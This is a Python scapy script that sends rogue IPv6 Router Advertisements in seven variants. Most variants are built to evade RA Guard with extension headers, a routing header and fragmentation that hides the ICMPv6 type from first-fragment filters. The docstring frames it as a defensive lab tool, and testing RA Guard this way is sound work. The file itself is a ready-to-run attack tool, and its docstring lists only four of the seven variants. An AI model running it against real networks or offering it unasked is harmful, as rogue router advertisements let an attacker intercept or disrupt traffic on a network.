#!/usr/bin/env python3
"""Craft and send a rogue IPv6 Router Advertisement in several evasion variants.
Defensive lab use only: run inside an isolated namespace on a lab host.

Variants:
  plain : RA directly after the IPv6 header (baseline)
  eh    : a Destination-Options extension header before the RA
  hbh   : a Hop-by-Hop extension header before the RA
  frag  : the RA carried in IPv6 fragments (RFC 7113 / 6980 evasion surface)
"""
import argparse
from scapy.all import (Ether, IPv6, IPv6ExtHdrDestOpt, IPv6ExtHdrHopByHop,
                       IPv6ExtHdrRouting, IPv6ExtHdrFragment, PadN, ICMPv6ND_RA,
                       ICMPv6NDOptPrefixInfo, ICMPv6NDOptSrcLLAddr,
                       get_if_hwaddr, sendp, fragment6, conf)
conf.verb = 0
ALL_NODES_MAC = "33:33:00:00:00:01"

def build(iface, variant, src_ip, prefix):
    ll = get_if_hwaddr(iface)
    ra = (ICMPv6ND_RA(routerlifetime=1800)
          / ICMPv6NDOptPrefixInfo(prefix=prefix, prefixlen=64, L=1, A=1,
                                  validlifetime=3600, preferredlifetime=1800)
          / ICMPv6NDOptSrcLLAddr(lladdr=ll))
    ip = IPv6(src=src_ip, dst="ff02::1", hlim=255)
    eth = Ether(src=ll, dst=ALL_NODES_MAC)
    if variant == "plain":
        return [eth / ip / ra]
    if variant == "eh":
        return [eth / ip / IPv6ExtHdrDestOpt(options=[PadN(optdata=b"\x00" * 2)]) / ra]
    if variant == "hbh":
        return [eth / ip / IPv6ExtHdrHopByHop(options=[PadN(optdata=b"\x00" * 2)]) / ra]
    if variant == "rh":
        return [eth / ip / IPv6ExtHdrRouting(type=0) / ra]
    if variant == "2eh":
        return [eth / ip / IPv6ExtHdrHopByHop(options=[PadN(optdata=b"\x00" * 2)])
                / IPv6ExtHdrDestOpt(options=[PadN(optdata=b"\x00" * 2)]) / ra]
    if variant == "frag":
        inner = IPv6(src=src_ip, dst="ff02::1", hlim=255) / IPv6ExtHdrFragment() / ra
        return [eth / f for f in fragment6(inner, 56)]
    if variant == "ehfrag":
        # RFC 7113 evasion: a large Destination-Options header fills the first fragment so
        # the ICMPv6 type lands in a NON-first fragment, hidden from first-fragment ACLs.
        big = IPv6ExtHdrDestOpt(options=[PadN(optdata=b"\x00" * 46)])
        inner = IPv6(src=src_ip, dst="ff02::1", hlim=255) / IPv6ExtHdrFragment() / big / ra
        return [eth / f for f in fragment6(inner, 56)]
    raise SystemExit(f"unknown variant: {variant}")

if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--iface", required=True)
    ap.add_argument("--variant", default="plain")
    ap.add_argument("--src", default="fe80::babe")
    ap.add_argument("--prefix", default="fd00:dead:beef::")
    ap.add_argument("--count", type=int, default=3)
    a = ap.parse_args()
    pkts = build(a.iface, a.variant, a.src, a.prefix)
    for _ in range(a.count):
        sendp(pkts, iface=a.iface, inter=0.1, verbose=0)
    print(f"sent variant={a.variant} count={a.count} on {a.iface}")
